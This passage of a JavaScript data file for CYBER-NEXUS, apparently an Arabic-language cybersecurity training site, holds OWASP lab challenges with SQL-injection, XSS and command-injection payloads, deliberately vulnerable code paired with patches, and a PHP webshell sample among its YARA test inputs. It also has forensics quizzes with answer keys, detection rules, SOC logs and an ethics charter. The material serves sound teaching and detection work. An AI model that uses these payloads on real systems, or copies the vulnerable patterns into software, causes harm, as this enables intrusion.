        code: "events = [\n    {\"parent\": \"winword.exe\", \"child\": \"powershell.exe\", \"cmd\": \"powershell -enc SQBFAFgA\"},\n    {\"parent\": \"explorer.exe\", \"child\": \"notepad.exe\", \"cmd\": \"notepad.exe notes.txt\"}\n]\nfor ev in events:\n    if ev[\"parent\"] in (\"winword.exe\", \"excel.exe\") and ev[\"child\"] in (\"cmd.exe\", \"powershell.exe\"):\n        print(\"[ALERT] Suspicious Office child process:\", ev)"
      }
    },
    {
      id: "openssl", name: "OpenSSL", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "الأداة الأساسية لتدقيق شهادات TLS، التحقق من سلاسل الثقة X.509، فحص خوارزميات التشفير المدعومة، وتوليد المفاتيح الآمنة.",
      docUrl: "https://docs.openssl.org/",
      commands: [
        { label: "فحص صلاحية شهادة TLS وتفاصيل المصدر", cmd: "openssl s_client -connect example.com:443 -servername example.com </dev/null 2>/dev/null | openssl x509 -noout -dates -issuer" }
      ],
      params: [{ f: "s_client", m: "محاكاة اتصال TLS لفحص الشهادة" }, { f: "x509 -dates", m: "طباعة تاريخ بداية ونهاية الصلاحية" }],
      labScript: {
        lang: "bash",
        title: "tls_cert_check.sh — فحص سريع لصلاحية الشهادات",
        code: "#!/usr/bin/env bash\nHOST=\"${1:-example.com}\"\necho | openssl s_client -connect \"$HOST:443\" -servername \"$HOST\" 2>/dev/null | openssl x509 -noout -subject -dates"
      }
    },
    {
      id: "iptables", name: "iptables", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "أداة التحكم في جدار حماية نواة Linux لتصفية الحزم الواردة والصادرة وحظر العناوين المهاجمة وتطبيق مبدأ المنع الافتراضي Default Deny.",
      docUrl: "https://netfilter.org/documentation/",
      commands: [
        { label: "حصر الوصول لـ SSH بالشبكة الإدارية الموثوقة", cmd: "sudo iptables -A INPUT -p tcp --dport 22 -s 10.10.0.0/24 -j ACCEPT" },
        { label: "عرض القواعد النشطة مع الأرقام وعدادات الحزم", cmd: "sudo iptables -L -v -n --line-numbers" }
      ],
      params: [{ f: "-A INPUT", m: "إضافة قاعدة لسلسلة الوارد" }, { f: "-j DROP / ACCEPT", m: "إسقاط الحزمة أو السماح بها" }],
      labScript: {
        lang: "bash",
        title: "firewall_baseline.sh — إعداد جدار حماية دفاعي أساسي",
        code: "#!/usr/bin/env bash\niptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT\niptables -A INPUT -i lo -j ACCEPT\niptables -A INPUT -p tcp --dport 443 -j ACCEPT\necho \"[+] Baseline rules template ready (apply with caution)\""
      }
    }
  ];

  const OWASP_CHALLENGES = [
    {
      id: "sqli", title: "1. تجاوز المصادقة عبر حقن SQL", tag: "A03:2021 Injection",
      scenario: "نموذج دخول يدمج اسم المستخدم مباشرة في استعلام SQL. أدخل حمولة تجعل الشرط يعود بـ True.",
      hint: "جرّب: ' OR '1'='1' --", samples: ["admin", "' OR '1'='1' --", "' OR 1=1 --"],
      breakdown: "دمج المدخلات مباشرة سمح بتغيير المنطق البرمجي للاستعلام وتجاوز التحقق من كلمة المرور.",
      vuln: "const sql = \"SELECT * FROM users WHERE username = '\" + user + \"' AND password = '\" + pass + \"'\";\ndb.query(sql);",
      patch: "const sql = \"SELECT * FROM users WHERE username = ? AND password_hash = ?\";\ndb.execute(sql, [user, hashedPass]);"
    },
    {
      id: "xss", title: "2. ثغرة البرمجة عبر المواقع المنعكسة (Reflected XSS)", tag: "A03:2021 XSS",
      scenario: "مربع بحث يحقن نص البحث مباشرة داخل DOM عبر innerHTML دون ترميز.",
      hint: "جرّب: <script>alert(1)</script> أو <img src=x onerror=alert(1)>", samples: ["cyber", "<script>alert(1)</script>", "<img src=x onerror=alert(1)>"],
      breakdown: "استخدام innerHTML مع مدخلات غير معقمة يتيح تنفيذ JavaScript في متصفح الضحية.",
      vuln: "resultBox.innerHTML = \"نتائج البحث عن: \" + searchQuery;",
      patch: "resultBox.textContent = \"نتائج البحث عن: \" + searchQuery;\n// Header: Content-Security-Policy: default-src 'self'; script-src 'self'"
    },
    {
      id: "idor", title: "3. الوصول المباشر غير المصرح به للكائنات (IDOR)", tag: "A01:2021 Broken Access Control",
      scenario: "أنت مسجل كمستخدم #102. بدّل الرقم في الطلب للوصول إلى ملف مستخدم آخر مثل #1 أو #100.",
      hint: "أدخل رقم معرف آخر مثل 1 أو 100", samples: ["102", "100", "1"],
      breakdown: "غياب التحقق في الخادم من ملكية السجل يتيح لأي مستخدم استعراض بيانات الآخرين بتغيير المعرف.",
      vuln: "app.get('/api/profile', (req, res) => {\n  res.json(db.findUserById(req.query.user_id));\n});",
      patch: "app.get('/api/profile', requireAuth, (req, res) => {\n  if (req.user.id !== req.query.user_id && req.user.role !== 'admin') return res.status(403).end();\n  res.json(db.findUserById(req.query.user_id));\n});"
    },
    {
      id: "cmdi", title: "4. ثغرة حقن أوامر النظام (Command Injection)", tag: "A03:2021 OS Command Injection",
      scenario: "أداة فحص ping تمرر عنوان المضيف إلى shell=True. احقن فاصل أوامر مثل ; id.",
      hint: "أدخل 127.0.0.1; id أو 8.8.8.8 && whoami", samples: ["8.8.8.8", "127.0.0.1; id", "8.8.8.8 && whoami"],
      breakdown: "استدعاء مترجم الأوامر مع مدخل غير مفحوص يمكّن المهاجم من تنفيذ أوامر نظام عشوائية.",
      vuln: "subprocess.check_output(f\"ping -c 1 {host}\", shell=True)",
      patch: "ip = str(ipaddress.ip_address(host))\nsubprocess.check_output([\"ping\", \"-c\", \"1\", ip], shell=False)"
    }
  ];

  const FORENSICS_ARTIFACTS = [
    {
      id: "spoofed_img",
      title: "الأثر 01: ملف صورة مرفق (invoice_scan.jpg)",
      declaredExt: ".jpg (JPEG Image)",
      size: "184 KB",
      timestamps: { created: "2026-11-27 09:12:04 UTC", modified: "2026-11-27 09:12:06 UTC", mftChanged: "2026-11-27 09:12:06 UTC" },
      metadata: ["FileName: invoice_scan.jpg", "Author: Unknown", "CompilerHint: Rich Header / MSVC", "Entropy: 7.48 (High)"],
      hexLines: [
        "00000000: 4d 5a 90 00 03 00 00 00  04 00 00 00 ff ff 00 00  |MZ..............|",
        "00000010: b8 00 00 00 00 00 00 00  40 00 00 00 00 00 00 00  |........@.......|",
        "00000030: 00 00 00 00 00 00 00 00  00 00 00 00 80 00 00 00  |................|",
        "00000040: 0e 1f ba 0e 00 b4 09 cd  21 b8 01 4c cd 21 54 68  |........!..L.!Th|",
        "00000050: 69 73 20 70 72 6f 67 72  61 6d 20 63 61 6e 6e 6f  |is program canno|",
        "00000080: 50 45 00 00 64 86 06 00  a1 4b 20 69 00 00 00 00  |PE..d....K i....|"
      ],
      question: "ما الحقيقة الجنائية التي تكشفها الترويسة السداسية عشرية (Magic Bytes) لهذا الملف؟",
      options: [
        "صورة JPEG سليمة بدأت بالبايتات FF D8 FF",
        "ملف تنفيذي Windows PE/EXE متنكر بامتداد .jpg (تبدأ بـ 4D 5A MZ وتحتوي توقيع PE)",
        "ملف أرشيف ZIP مضغوط",
        "وثيقة PDF مشفرة"
      ],
      correctIndex: 1,
      explanation: "أول بايتين هما 4D 5A (MZ) مع رسالة DOS Stub وترويسة PE (50 45 00 00) عند الإزاحة 0x80، مما يثبت أنه برنامج تنفيذي منتحل لامتداد صورة."
    },
    {
      id: "timestomped_pdf",
      title: "الأثر 02: مستند مالي مشبوه (salary_update.pdf)",
      declaredExt: ".pdf (PDF Document)",
      size: "62 KB",
      timestamps: { created: "2021-03-01 00:00:00 UTC ($SI)", modified: "2021-03-01 00:00:00 UTC ($SI)", mftChanged: "2026-11-27 14:22:18 UTC ($FN)" },
      metadata: ["HeaderMagic: 25 50 44 46 (%PDF-1.7)", "Producer: Custom Script", "SuspiciousObjects: /OpenAction -> /JavaScript", "EmbeddedURL: http://198.51.100.77/stage2"],
      hexLines: [
        "00000000: 25 50 44 46 2d 31 2e 37  0a 31 20 30 20 6f 62 6a  |%PDF-1.7.1 0 obj|",
        "00000010: 3c 3c 2f 54 79 70 65 2f  43 61 74 61 6c 6f 67 2f  |<</Type/Catalog/|",
        "00000020: 4f 70 65 6e 41 63 74 69  6f 6e 20 32 20 30 20 52  |OpenAction 2 0 R|",
        "00000030: 3e 3e 0a 65 6e 64 6f 62  6a 0a 32 20 30 20 6f 62  |>>.endobj.2 0 ob|",
        "00000040: 6a 3c 3c 2f 53 2f 4a 61  76 61 53 63 72 69 70 74  |j<</S/JavaScript|",
        "00000050: 2f 4a 53 28 61 70 70 2e  6c 61 75 6e 63 68 55 52  |/JS(app.launchUR|"
      ],
      question: "ما الدليلان اللذان يكشفان التلاعب في هذا المستند؟",
      options: [
        "المستند طبيعي ولا يحوي أي مؤشرات",
        "تزوير التاريخ الزمني (Timestomping بين $SI و$FN) مع كائن /OpenAction و/JavaScript مدمج",
        "حجمه 62 كيلوبايت فقط",
        "إصدار PDF-1.7 غير مدعوم"
      ],
      correctIndex: 1,
      explanation: "سجل $STANDARD_INFORMATION يرجع لعام 2021 بينما $FILE_NAME يظهر تاريخ الإنشاء الحقيقي في 2026، بالإضافة لوجود /OpenAction لتشغيل JavaScript تلقائيًا."
    },
    {
      id: "polyglot_png",
      title: "الأثر 03: صورة شعار مخترقة (logo_banner.png)",
      declaredExt: ".png (PNG Image)",
      size: "412 KB",
      timestamps: { created: "2026-11-26 18:40:10 UTC", modified: "2026-11-27 02:15:44 UTC", mftChanged: "2026-11-27 02:15:44 UTC" },
      metadata: ["HeaderMagic: 89 50 4E 47 (Valid PNG)", "IEND Offset: 0x00052000", "TrailingDataAfterIEND: 74 KB", "DetectedTrailingMagic: 50 4B 03 04 (PK..)"],
      hexLines: [
        "00000000: 89 50 4e 47 0d 0a 1a 0a  00 00 00 0d 49 48 44 52  |.PNG........IHDR|",
        "00052000: 00 00 00 00 49 45 4e 44  ae 42 60 82 50 4b 03 04  |....IEND.B`.PK..|",
        "00052010: 14 00 00 00 08 00 8b 7a  77 59 00 00 00 00 70 61  |.......zwY....pa|",
        "00052020: 79 6c 6f 61 64 2e 70 73  31 50 4b 01 02 14 00 14  |yload.ps1PK.....|"
      ],
      question: "ماذا أخفى المهاجم بعد نهاية صورة PNG (بعد علامة IEND)؟",
      options: [
        "بيانات ألوان إضافية",
        "أرشيف ZIP مرفق (50 4B 03 04) يحتوي ملف payload.ps1",
        "ترويسة ELF لنظام لينكس",
        "توقيع SHA-256"
      ],
      correctIndex: 1,
      explanation: "علامة IEND (49 45 4E 44 AE 42 60 82) تنهي ملف PNG رسميًا؛ وظهور التوقيع 50 4B 03 04 بعدها مباشرة يكشف دمج أرشيف ZIP يحوي payload.ps1."
    }
  ];

  const YARA_SAMPLES = [
    { id: "sample_1", name: "artifact_dropper.bin (Memory Strings)", content: "KERNEL32.dll\nVirtualAllocEx\nWriteProcessMemory\nCreateRemoteThread\nhttp://198.51.100.77/gate.php\ncmd.exe /c whoami" },
    { id: "sample_2", name: "upload_avatar.php (Web Uploads)", content: "<?php\n// innocent comment\nif(isset($_POST['x'])) { eval(base64_decode($_POST['x'])); }\n?>" },
    { id: "sample_3", name: "ps_telemetry.log (Sysmon Event 1)", content: "EventID=1 Image=powershell.exe ParentImage=winword.exe CommandLine=\"powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA\"" },
    { id: "sample_4", name: "nginx_access.log (Web Server)", content: "10.0.2.14 GET /index.html 200 OK\n198.51.100.77 GET /api/user?id=1 UNION SELECT 1,2,3 403\n198.51.100.77 GET /backup.sql 200" },
    { id: "sample_5", name: "clean_readme.txt (Baseline Clean)", content: "Welcome to CYBER-NEXUS documentation. Standard maintenance completed at 08:00 UTC." }
  ];

  const YARA_PRESETS = [
    {
      id: "injection",
      label: "قاعدة حقن العمليات (Process Injection)",
      rule: "rule Detect_Process_Injection {\n  meta:\n    author = \"Eng. Hosam Marzah\"\n    severity = \"critical\"\n  strings:\n    $api1 = \"VirtualAllocEx\"\n    $api2 = \"WriteProcessMemory\"\n    $api3 = \"CreateRemoteThread\"\n  condition:\n    2 of them\n}"
    },
    {
      id: "webshell",
      label: "قاعدة كشف WebShell PHP",
      rule: "rule Detect_PHP_WebShell {\n  meta:\n    severity = \"high\"\n  strings:\n    $php = \"<?php\"\n    $exec = \"eval(\"\n    $dec = \"base64_decode\"\n  condition:\n    all of them\n}"
    },
    {
      id: "ps_encoded",
      label: "قاعدة PowerShell المشفر من Office",
      rule: "rule Detect_Office_Encoded_PS {\n  meta:\n    tactic = \"TA0002 Execution\"\n  strings:\n    $parent = \"winword.exe\"\n    $ps = \"powershell.exe\"\n    $enc = \"-EncodedCommand\"\n  condition:\n    all of them\n}"
    }
  ];

  const SOC_RAW_LOGS = [
    { id: 1, src: "NGINX", sev: "INFO", line: "10.0.2.14 - - [27/Nov/2026:14:01:05 +0000] \"GET / HTTP/1.1\" 200 4520 \"-\" \"Mozilla/5.0\"" },
    { id: 2, src: "SSHD", sev: "WARN", line: "Nov 27 14:02:01 web-prod-01 sshd[4410]: Failed password for invalid user admin from 198.51.100.77 port 52310 ssh2" },
    { id: 3, src: "SSHD", sev: "WARN", line: "Nov 27 14:02:03 web-prod-01 sshd[4410]: Failed password for root from 198.51.100.77 port 52312 ssh2" },
    { id: 4, src: "NGINX", sev: "WARN", line: "198.51.100.77 - - [27/Nov/2026:14:02:40 +0000] \"GET /.env HTTP/1.1\" 404 153 \"-\" \"python-requests/2.31.0\"" },
    { id: 5, src: "NGINX", sev: "CRITICAL", line: "198.51.100.77 - - [27/Nov/2026:14:02:44 +0000] \"GET /backup.sql HTTP/1.1\" 200 245760 \"-\" \"python-requests/2.31.0\"" },
    { id: 6, src: "NGINX", sev: "WARN", line: "198.51.100.77 - - [27/Nov/2026:14:03:02 +0000] \"GET /api/user?id=1%20UNION%20SELECT HTTP/1.1\" 403 312 \"-\" \"sqlmap/1.8\"" },
    { id: 7, src: "SSHD", sev: "INFO", line: "Nov 27 14:04:15 web-prod-01 sshd[4492]: Accepted publickey for ops-eng from 10.0.0.5 port 49100 ssh2" }
  ];

  const MITRE_TACTICS = [
    { id: "TA0043", en: "Reconnaissance", ar: "الاستطلاع وجمع المعلومات", goal: "جمع معلومات عن النطاقات والخدمات والموظفين قبل الاشتباك الهجومي.", techs: ["T1595 Active Scanning", "T1593 Open Websites", "T1589 Identity Info"], signals: ["ارتفاع طلبات 404/403 من IP واحد", "تنبيهات مسح المنافذ SYN Scan"], mitigations: ["تقليل سطح الهجوم وإزالة النطاقات التجريبية", "تفعيل WAF وحدود المعدل Rate Limiting"] },
    { id: "TA0001", en: "Initial Access", ar: "الوصول الأولي", goal: "تحقيق موطئ قدم أول داخل الشبكة عبر التصيد أو استغلال ثغرة أو حساب مسرب.", techs: ["T1566 Phishing", "T1190 Public-Facing App", "T1078 Valid Accounts"], signals: ["دخول ناجح من موقع جغرافي شاذ", "طلبات مشبوهة تجاه /admin"], mitigations: ["فرض MFA المقاوم للتصيد FIDO2", "تحديث الأنظمة المكشوفة دوريًا"] },
    { id: "TA0002", en: "Execution", ar: "التنفيذ", goal: "تشغيل أوامر أو سكربتات ضارة على النظام المستهدف.", techs: ["T1059 Scripting Interpreter", "T1204 User Execution"], signals: ["Event ID 4688 أو Sysmon 1 يظهر Winword -> PowerShell", "أوامر مشفرة بـ Base64"], mitigations: ["قوائم السماح للتطبيقات AppLocker", "تقييد PowerShell Constrained Mode"] },
    { id: "TA0003", en: "Persistence", ar: "الحفاظ على البقاء", goal: "ضمان استمرار الوصول حتى بعد إعادة التشغيل أو تغيير كلمات المرور.", techs: ["T1053 Scheduled Task", "T1098 Account Manipulation", "T1543 System Process"], signals: ["تعديل غير مصرح به في crontab أو Run Keys", "إضافة مفاتيح authorized_keys"], mitigations: ["مراقبة سلامة الملفات FIM", "مراجعة المهام المجدولة دوريًا"] },
    { id: "TA0004", en: "Privilege Escalation", ar: "تصعيد الصلاحيات", goal: "الانتقال من حساب محدود إلى صلاحيات root أو SYSTEM.", techs: ["T1548 Abuse Elevation", "T1068 Exploitation for PrivEsc"], signals: ["تنفيذ sudo شاذ من حسابات خدمية", "تعديل عضوية الإداريين"], mitigations: ["تطبيق مبدأ أقل الصلاحيات", "تدقيق النظام عبر Lynis وتصحيح النواة"] },
    { id: "TA0005", en: "Defense Evasion", ar: "تجنب الرصد والدفاع", goal: "إخفاء النشاط وتعطيل المراقبة أو مسح السجلات.", techs: ["T1070 Indicator Removal", "T1027 Obfuscated Files", "T1562 Impair Defenses"], signals: ["انقطاع نبض وكيل السجلات", "Event ID 1102 مسح سجل الأمان"], mitigations: ["إرسال السجلات لحظيًا لـ SIEM المركزي", "تفعيل Tamper Protection في EDR"] },
    { id: "TA0006", en: "Credential Access", ar: "الوصول لبيانات الاعتماد", goal: "سرقة كلمات المرور أو الهاشات أو تذاكر Kerberos.", techs: ["T1110 Brute Force", "T1558 Steal Kerberos Tickets", "T1003 OS Credential Dumping"], signals: ["قفزة في الحدث 4625", "قراءة عملية lsass.exe"], mitigations: ["تفعيل Credential Guard وProtected Users", "استخدام خزائن الأسرار وحظر التخمين"] },
    { id: "TA0008", en: "Lateral Movement", ar: "الحركة الجانبية", goal: "الانتقال من جهاز مخترق إلى خوادم أخرى داخل الشبكة.", techs: ["T1021 Remote Services", "T1550 Pass-the-Hash/Ticket"], signals: ["دخول RDP/SMB غير معتاد بين محطات العمل", "تذاكر TGS شاذة"], mitigations: ["عزل الشبكات Segmentation", "تطبيق LAPS ومنع إعادة استخدام كلمات المرور"] },
    { id: "TA0010", en: "Exfiltration", ar: "تهريب البيانات", goal: "إخراج البيانات الحساسة إلى خارج الشبكة المؤسسية.", techs: ["T1041 C2 Channel", "T1567 Web Service Exfil", "T1048 Alternative Protocol"], signals: ["ارتفاع شاذ في Outbound Bytes", "استعلامات DNS طويلة ومشفرة"], mitigations: ["سياسات DLP وتقييد الخروج Egress Filtering", "عزل قواعد البيانات عن الإنترنت"] },
    { id: "TA0040", en: "Impact", ar: "التأثير والتعطيل", goal: "تشفير البيانات أو تخريب الأنظمة أو تعطيل الخدمة.", techs: ["T1486 Data Encrypted for Impact", "T1490 Inhibit System Recovery"], signals: ["حذف نسخ الظل vssadmin", "معدل تعديل وامتدادات ملفات متسارع"], mitigations: ["نسخ احتياطية معزولة Immutable Backups", "عزل تلقائي من EDR عند رصد التشفير"] }
  ];

  const GLOSSARY = [
    ["Zero-Day", "ثغرة يوم الصفر", "ثغرة مكتشفة حديثًا لم يصدر لها ترقيع رسمي بعد."],
    ["CIA Triad", "مثلث السرية والسلامة والتوافر", "الركائز الثلاث لأمن المعلومات: Confidentiality, Integrity, Availability."],
    ["Defense in Depth", "الدفاع المتعمق", "تطبيق طبقات أمنية مستقلة بحيث تحمي الطبقة التالية عند اختراق الأولى."],
    ["Least Privilege", "أقل الصلاحيات", "منح المستخدم أو الخدمة الحد الأدنى فقط من الصلاحيات اللازمة."],
    ["Zero Trust", "معمارية انعدام الثقة", "التحقق المستمر من كل طلب وهوية وجهاز حتى داخل الشبكة الداخلية."],
    ["Attack Surface", "سطح الهجوم", "مجموع المنافذ والواجهات والخدمات المكشوفة القابلة للاستهداف."],
    ["CVE", "معرف الثغرات الشائعة", "معرّف قياسي دولي لتوثيق الثغرات المنشورة."],
    ["CVSS", "مقياس خطورة الثغرات", "تقييم رقمي من 0 إلى 10 لشدة الثغرة وأثرها."],
    ["SQL Injection", "حقن SQL", "تمرير شيفرة SQL عبر مدخلات المستخدم للتلاعب بقاعدة البيانات."],
    ["XSS", "البرمجة عبر المواقع", "حقن JavaScript ينفذ داخل متصفح الضحية ضمن سياق الموقع الموثوق."],
    ["CSRF", "تزوير الطلبات عبر المواقع", "إجبار متصفح مستخدم مصادق على إرسال طلب غير مقصود."],
    ["IDOR", "الوصول المباشر للكائنات", "تغيير معرف السجل في الطلب للوصول إلى بيانات مستخدمين آخرين."],
    ["SSRF", "تزوير طلبات جانب الخادم", "دفع الخادم لمخاطبة موارد داخلية أو Metadata السحابة."],
    ["RCE", "تنفيذ الأوامر عن بُعد", "ثغرة تمكّن المهاجم من تشغيل أوامر على الخادم المستهدف."],
    ["CSP", "سياسة أمان المحتوى", "ترويسة تحدد مصادر السكربتات المسموح تنفيذها للحد من XSS."],
    ["HSTS", "أمان النقل الصارم", "ترويسة تلزم المتصفح باستخدام HTTPS المشفر فقط."],
    ["Clickjacking", "النقر الخادع", "خداع المستخدم للنقر عبر تضمين الصفحة داخل iframe شفاف."],
    ["WAF", "جدار حماية تطبيقات الويب", "حاجز يفحص حركة HTTP لحجب أنماط الهجوم الشائعة."],
    ["SIEM", "إدارة المعلومات والأحداث الأمنية", "منصة لجمع السجلات وربطها واكتشاف الحوادث لحظيًا."],
    ["SOAR", "أتمتة الاستجابة الأمنية", "ربط تنبيهات SIEM بكتيبات لعب آلية لتسريع الاحتواء."],
    ["EDR", "الكشف والاستجابة الطرفية", "وكيل يراقب العمليات والذاكرة والشبكة على الأجهزة لردع التهديدات."],
    ["XDR", "الكشف والاستجابة الممتد", "دمج رؤية الأجهزة الطرفية والشبكة والبريد والسحابة في لوحة موحدة."],
    ["IOC", "مؤشر الاختراق", "دليل ملموس على اختراق مثل هاش ملف ضار أو IP خبيث."],
    ["TTP", "التكتيكات والتقنيات والإجراءات", "توصيف سلوك ومنهجية عمل المهاجم وفق أطر مثل MITRE."],
    ["Threat Hunting", "اصطياد التهديدات", "بحث استباقي قائم على الفرضيات لاكتشاف الاختراقات الخفية."],
    ["PICERL", "دورة الاستجابة للحوادث", "الإعداد، الكشف، الاحتواء، الاستئصال، التعافي، والدروس المستفادة."],
    ["Chain of Custody", "سلسلة الحيازة الرقمية", "توثيق كامل لحفظ الأدلة ونزاهتها لقبولها قانونيًا."],
    ["Memory Forensics", "جنائيات الذاكرة", "تحليل تفريغ RAM لاستخلاص العمليات الخفية ومفاتيح التشفير."],
    ["Magic Bytes", "البايتات السحرية", "أول بايتات في الملف تحدد نوعه الحقيقي بغض النظر عن الامتداد."],
    ["Timestomping", "تزوير الطوابع الزمنية", "تعديل تواريخ الملف لإخفاء وقت زرع البرمجية الخبيثة."],
    ["Entropy", "الإنتروبيا", "مقياس العشوائية؛ ارتفاعها في الملفات يشير غالبًا إلى ضغط أو تشفير."],
    ["PE Header", "ترويسة الملفات التنفيذية", "بنية ملفات EXE/DLL في Windows وتضم الأقسام وجدول الاستيراد IAT."],
    ["Packing", "حشو وضغط التنفيذيات", "ضغط أو تعمية الملف التنفيذي لتصعيب التحليل الساكن."],
    ["Process Hollowing", "تفريغ وحقن العملية", "تشغيل عملية شرعية متوقفة واستبدال ذاكرتها بشيفرة خبيثة."],
    ["Decompilation", "إعادة بناء الشيفرة", "تحويل لغة الآلة إلى تمثيل قريب من لغة C عبر Ghidra."],
    ["YARA Rule", "قاعدة YARA", "صيغة معيارية لمطابقة السلاسل والبايتات لاكتشاف العينات الخبيثة."],
    ["Sigma Rule", "قاعدة Sigma", "تنسيق موحد لقواعد الكشف في السجلات قابل للتحويل لأي SIEM."],
    ["Sysmon", "مراقب النظام", "أداة Windows توثق إنشاء العمليات والاتصالات وتجزئة الملفات بدقة."],
    ["Kerberoasting", "هجوم تذاكر Kerberos", "طلب تذاكر TGS لحسابات الخدمة لكسر كلمات مرورها أوفلاين."],
    ["Pass-the-Hash", "تمرير التجزئة", "استخدام NTLM hash للمصادقة دون معرفة كلمة المرور النصية."],
    ["DCSync", "مزامنة متحكم النطاق", "انتحال صلاحية المزامنة لسحب تجزئات كلمات مرور النطاق."],
    ["gMSA", "حساب خدمة مدار جماعيًا", "حساب خدمة بكلمة مرور طويلة تتغير تلقائيًا لمقاومة Kerberoasting."],
    ["Hashing", "التجزئة التشفيرية", "تحويل البيانات لبصمة ثابتة الطول باتجاه واحد مثل SHA-256."],
    ["Salt", "المملّح العشوائي", "قيمة فريدة تضاف لكلمة المرور قبل التجزئة لإفشال جداول Rainbow."],
    ["Argon2id", "خوارزمية تجزئة كلمات المرور", "الخوارزمية الأحدث والأقوى لتخزين كلمات المرور بأمان."],
    ["AES-256-GCM", "التشفير المتماثل المصادق", "خوارزمية تشفير حديثة توفر السرية وسلامة البيانات معًا."],
    ["PKI", "البنية للمفاتيح العامة", "إطار عمل الشهادات X.509 وجهات الإصدار لإدارة الثقة."],
    ["TLS 1.3", "أمان طبقة النقل", "أحدث بروتوكول لتشفير الاتصالات مع ميزة Forward Secrecy."],
    ["MITM", "هجوم الوسيط", "اعتراض الاتصال بين طرفين لقراءة البيانات أو تعديلها."],
    ["ARP Spoofing", "انتحال ARP", "تضليل الشبكة المحلية بربط IP البوابة بعنوان MAC المهاجم."],
    ["VLAN", "الشبكة المحلية الافتراضية", "عزل منطقي لحركة الشبكة للحد من الحركة الجانبية."],
    ["Subnetting", "تقسيم الشبكات الفرعية", "تقسيم نطاق IP إلى شبكات أصغر لتحسين الأمان والأداء."],
    ["IDS / IPS", "كشف ومنع التسلل", "أنظمة مراقبة الحزم لاكتشاف الهجمات أو حظرها لحظيًا."],
    ["Privilege Escalation", "تصعيد الصلاحيات", "الانتقال من مستخدم محدود إلى صلاحيات إدارية عليا."],
    ["Lateral Movement", "الحركة الجانبية", "تمدد المهاجم من جهاز مخترق نحو خوادم أخرى بالشبكة."],
    ["OSINT", "استخبارات المصادر المفتوحة", "جمع المعلومات المتاحة علنًا دون تفاعل هجومي مباشر."],
    ["Fuzzing", "الاختبار بالعشوائية", "إرسال مدخلات آلية كبيرة لاكتشاف الأعطال أو المسارات المخفية."],
    ["JWT", "رمز الويب JSON", "تنسيق موقع رقميًا لنقل مطالبات الهوية بين العميل والخادم."],
    ["SAST / DAST", "فحص الشيفرة والتطبيق", "SAST يفحص الشيفرة الساكنة وDAST يفحص التطبيق أثناء التشغيل."],
    ["SBOM", "قائمة مكونات البرمجيات", "جرد شامل للمكتبات والحزم لتتبع ثغرات سلسلة الإمداد."],
    ["Prompt Injection", "حقن أوامر النموذج اللغوي", "تضليل تطبيقات LLM لتجاوز القيود أو تسريب التعليمات."],
    ["IMDSv2", "خدمة بيانات السحابة المؤمنة", "آلية في AWS تتطلب رمز جلسة لحماية Metadata من SSRF."],
    ["DNS Tunneling", "الأنفاق عبر DNS", "تهريب بيانات أو أوامر عبر استعلامات النطاقات المشفرة."],
    ["Responsible Disclosure", "الإفصاح المسؤول", "إبلاغ الجهة المالكة بالثغرة سرًا لمنحها وقتًا للإصلاح قبل النشر."]
  ];

  const MENTORSHIP_CHARTER = {
    blueprint: [
      { t: "01. أتقن الأساسيات الصلبة قبل سباق الأدوات", d: "الأدوات تتبدل كل عام، أما فهم TCP/IP ونواة Linux وبنية الذاكرة ومنطق الويب فهو رصيدك الدائم الذي يميزك كمهندس حقيقي." },
      { t: "02. التزم بمنهجية التدرج الثلاثي", d: "لا تقفز إلى استغلال الثغرات قبل إتقان مرحلة المبتدئ والمتوسط؛ كل اختبار مرحلي هنا صُمم ليثبت فهمك قبل الانتقال." },
      { t: "03. ابنِ مختبرك المنزلي ووثّق تجاربك", d: "ساعة عملية واحدة في تحليل ملف PCAP أو تفريغ ذاكرة أو كتابة قاعدة YARA تفوق عشر ساعات من المشاهدة السلبية." },
      { t: "04. اجمع بين عقلية الهجوم وعين الدفاع", d: "المختبر المحترف لا يكتفي باكتشاف الثغرة؛ بل يكتب الكود المحصن، وقاعدة الكشف Sigma/YARA، والتقرير الهندسي الواضح." },
      { t: "05. الانضباط القانوني والأخلاقي خط أحمر", d: "سمعتك المهنية هي أثمن ما تملك؛ اجعل معرفتك درعًا لحماية الأنظمة ومقصورة على المختبرات والتفويض الرسمي." }
    ],
    charter: [
      "جميع المناهج والأدوات والمختبرات في CYBER-NEXUS مخصصة حصرًا للتعليم الأكاديمي والدفاع السيبراني وتطوير الكفاءات العربية.",
      "يُحظر تمامًا تطبيق أي فحص نشط أو اختبار اختراق ضد أي نظام أو موقع أو شبكة دون تفويض كتابي صريح ومسبق.",
      "السيادة الأخلاقية والمهنية تعني توظيف المهارة لإغلاق الثغرات وبناء بنية رقمية آمنة ومسؤولة.",
      "الالتزام التام بمبادئ الإفصاح المسؤول (Responsible Disclosure) والقوانين المنظمة لأمن المعلومات."
    ]
  };

  window.CYBER_NEXUS_DATA = {
    SPECIALIZATIONS,
    TOOLS,
    OWASP_CHALLENGES,
    FORENSICS_ARTIFACTS,
    YARA_SAMPLES,
    YARA_PRESETS,
    SOC_RAW_LOGS,
    MITRE_TACTICS,
    GLOSSARY,
    MENTORSHIP_CHARTER
  };
})();
